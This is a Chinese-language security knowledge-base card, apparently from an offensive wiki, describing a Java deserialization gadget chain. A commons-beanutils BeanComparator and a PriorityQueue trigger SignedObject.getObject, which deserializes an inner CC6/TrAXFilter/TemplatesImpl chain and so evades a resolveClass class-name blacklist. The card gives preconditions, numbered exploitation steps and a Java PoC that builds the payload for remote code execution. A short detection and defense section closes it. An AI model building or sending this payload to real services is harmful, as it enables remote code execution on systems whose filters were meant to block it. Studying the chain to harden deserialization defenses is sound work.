---
id: web-java-deser-commonsbeanutils-beancomparator-signedobject-secondary
title: CB BeanComparator 以 property=object 触发 SignedObject.getObject 二次反序列化，绕过 resolveClass 类名黑名单
type: scenario
domain: web
path: web/java/deserialization/comparator
technique: cb-beancomparator-property-getter-signedobject-secondary-deser
tags:
- java
- deserialization
- gadget
- commons-beanutils
- beancomparator
- signedobject
- priorityqueue
- secondary-deserialization
- blacklist-bypass
- templatesimpl
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1165
  verified_at: '2026-12-13T14:48:33+08:00'
  notes: 已对照原文及全部 19 张图片核对：BeanComparator 以 property=object 触发 SignedObject.getObject 二次反序列化、PriorityQueue 先放占位后反射改写 property 与 queue 数组的构造顺序、SignedObject 内层 CC6 与 TrAXFilter/TemplatesImpl 链均与原文代码一致；resolveClass 类名黑名单只作用于外层流的机制成立；图 01 弹出计算器为端到端证明；PoC 未本机复跑；文中测试依赖版本属环境信息未写入 affected_versions
url: /docs/web/java/deserialization/comparator/web-java-deser-commonsbeanutils-beancomparator-signedobject-secondary/
draft: false
kb_aliases:
- BeanComparator SignedObject 二次反序列化
- CB 链绕黑名单
- property=object 触发 getObject
- PriorityQueue 比较器触发 getter
- SignedObject 内层 CC6
- 类名黑名单绕过二次反序列化
---

## 一句话结论

当反序列化入口用 `ObjectInputStream` 子类在 `resolveClass` 里按类名黑名单封掉 CC/CC4 的 `TiedMapEntry`、`ChainedTransformer`、`InstantiateTransformer`、`TrAXFilter`、`TemplatesImpl` 等直接链时，可把内层 CC6+TrAXFilter 链封进 `java.security.SignedObject` 的 `content`，外层用 commons-beanutils 的 `BeanComparator`（`property="object"`）+ `PriorityQueue`：反序列化重建堆时 `compare` 调 `PropertyUtils.getProperty(o,"object")` → `SignedObject.getObject()`，后者内部新建普通 `ObjectInputStream` 反序列化 content，黑名单只作用于外层流，内层链照常触发字节码执行。

## 原理

- **黑名单只覆盖外层流**：自定义 `ObjectInputStream.resolveClass` 的类名检查只发生在当前这个流实例上。`SignedObject.getObject()` 内部执行 `new ObjectInputStream(new ByteArrayInputStream(content)).readObject()`——JDK 原生流，不继承目标的黑名单子类，内层放任何被禁类（TiedMapEntry、ChainedTransformer、TrAXFilter、TemplatesImpl）都不会被拦截。
- **为什么用 BeanComparator 当触发点**：`BeanComparator.compare(o1, o2)` 用 `PropertyUtils.getProperty(o1, property)` 反射调用 getter。把 `property` 反射改为 `"object"` 后，`compare` 第一次取属性就会调用 `SignedObject.getObject()`，在 getter 内部完成内层反序列化。
- **谁调用 compare**：`PriorityQueue.readObject` 重建堆时执行 `heapify` → `siftDown` → `siftDownUsingComparator` → `comparator.compare(queue[i], queue[child])`，队列元素即两个 `SignedObject`。
- **构造期避坑**：`BeanComparator` 的 property 不能在 `queue.add()` 之前就设成 `"object"`——`PriorityQueue.add` 也会调用 `compare`，会把内层链提前触发/抛错。正确顺序是先建 `new PriorityQueue(2, new BeanComparator())` 并 add 两个无害占位（如 `1`），再反射把 property 改为 `"object"`、把 `queue` 数组替换成两个 `SignedObject` 实例；序列化只流化最终的 queue 数组与 comparator 字段。
- **SignedObject 的构造要求**：`new SignedObject(Serializable content, PrivateKey, Signature)` 在构造时就把 content 序列化进内部 byte 数组，需要 DSA/RSA 私钥与对应 `Signature` 实例；content 的 `readObject` 发生在目标端 `getObject()` 时。
- **内层 CC6 链**：`HashMap.readObject` → `TiedMapEntry.hashCode` → `getValue` → `LazyMap.get` → `ChainedTransformer.transform` → `ConstantTransformer(TrAXFilter.class)` + `InstantiateTransformer` 实例化 `TrAXFilter(Templates)` → 构造器内 `templates.newTransformer()` → `TemplatesImpl` defineClass 执行 `_bytecodes`。`inner.remove("aaa")` 用于清掉占位，确保目标端 `LazyMap.get` 重新走 `factory.transform`。

## 触发条件

- 反序列化入口为「类名黑名单」式过滤（`resolveClass` 抛 `InvalidClassException`），且黑名单未禁 `java.security.SignedObject`、`org.apache.commons.beanutils.BeanComparator`、`java.util.PriorityQueue`、`LazyMap`/`HashMap`；
- classpath 存在 commons-beanutils（提供 `BeanComparator`/`PropertyUtils`）、commons-collections（内层 CC 链）、JDK Xalan `TemplatesImpl`/`TrAXFilter`；
- 目标 JDK 仍允许 `TemplatesImpl` 定义字节码（JDK 8 或未做模块封装的组合）；
- 攻击者能生成任意 Serializable 内层对象（content 不受入口过滤约束，因为它被外层流写进 byte 数组）。

## 利用步骤

1. 用 javassist 生成继承 `AbstractTranslet` 的恶意类字节码（构造器内执行命令），填入 `TemplatesImpl._bytecodes`，设 `_name`、`_tfactory`。
2. 组内层 CC6：`ChainedTransformer[ConstantTransformer(TrAXFilter.class), InstantiateTransformer(Templates, templatesImpl)]` 塞进 `LazyMap.factory`，用 `TiedMapEntry(lazyMap,"aaa")` 作 `HashMap` 键；`remove("aaa")` 清缓存。
3. 生成 DSA 密钥对，`new SignedObject(内层 HashMap, privateKey, Signature)` 把内层整条链封进 content。
4. 建 `PriorityQueue(2, new BeanComparator())`，先 `add(1)` 两次；反射写 `comparator.property="object"`，再把 `queue` 数组替换为 `{signedObject, signedObject}`。
5. 序列化外层 `PriorityQueue` 并提交到反序列化入口；目标端重建堆时触发 `getObject()` → 内层 CC6 → `TrAXFilter` → `TemplatesImpl` 执行字节码。
6. 若目标抛 `InvalidClassException`，说明 SignedObject/BeanComparator/PriorityQueue 也被黑名单覆盖，应换其他二次反序列化载体（动态代理 getter、RMIConnector、Jackson POJONode 等）。

## PoC

```java
// 省略 javassist 生成 AbstractTranslet 字节码与 setField 反射工具
TemplatesImpl obj = new TemplatesImpl();
setField(obj, "_bytecodes", new byte[][]{evilTransletBytes});
setField(obj, "_name", "HelloTemplatesImpl");
setField(obj, "_tfactory", new TransformerFactoryImpl());

Transformer[] ts = {
    new ConstantTransformer(TrAXFilter.class),
    new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{obj})
};
ChainedTransformer ct = new ChainedTransformer(ts);
Map inner = new HashMap();
Map lazy = LazyMap.decorate(inner, new ConstantTransformer(1));
TiedMapEntry entry = new TiedMapEntry(lazy, "aaa");
HashMap content = new HashMap();
content.put(entry, "bbb");
inner.remove("aaa");
setField(lazy, "factory", ct);

KeyPairGenerator kpg = KeyPairGenerator.getInstance("DSA");
kpg.initialize(1024);
PrivateKey sk = kpg.genKeyPair().getPrivate();
SignedObject so = new SignedObject(content, sk, Signature.getInstance("DSA"));

BeanComparator comparator = new BeanComparator();
Queue queue = new PriorityQueue(2, comparator);
queue.add(1); queue.add(1);                    // property 未设，不触发危险 getter
setField(comparator, "property", "object");    // getProperty(so,"object") -> so.getObject()
setField(queue, "queue", new Object[]{so, so});
// ObjectOutputStream.writeObject(queue) 后 Base64 提交
```

## 变体与关联

- 同一 SignedObject 嵌套流原语的其他外层触发：PriorityQueue 动态代理 getter 见 [[web-java-deser-comparator-priorityqueue-proxy-getter-signedobject-second-deser]]；Jackson POJONode 短链见 [[web-java-deserialization-jackson-signedobject-getobject-short-chain]]；RMIConnector `/stub/` 见 [[web-java-deser-readobject-reflection-rmiconnector-secondary]] 与 [[web-java-deser-serialkiller-blacklist-cc7-invoker-rmiconnector-secondary]]。
- 外层不用 SignedObject 时，BeanComparator+PriorityQueue 直接对 `TemplatesImpl` 取 `outputProperties` 的常规 CB1 链见 [[web-java-deser-commonsbeanutils-cb1-beancomparator-priorityqueue]]；本卡差异在于 comparator 的 property 改成 `object` 专门打 SignedObject 的 getter。
- 内层链可换成任何被黑名单封禁的链（CC4、Jackson、SnakeYAML 等），SignedObject 只是"流隔离"载体。

## 检测与防御

- 用 JEP 290 `ObjectInputFilter` 白名单而非类名黑名单；黑名单即使补了 `SignedObject`，仍有 RMIConnector、动态代理、Jackson、各类"内部再 new ObjectInputStream"的类可作嵌套流载体，应在过滤器层限制嵌套反序列化/危险类组合。
- 移除 commons-beanutils、commons-collections 等非必要依赖；对入口流开启 `resolveClass` 白名单时同时拒绝 `writeReplace`/`readResolve` 引发的异常路径。
- 检测：一次请求中出现两层反序列化行为、流内出现 `java.security.SignedObject`/`BeanComparator`/`PriorityQueue` 组合、`SignedObject.getObject` 相关调用栈。
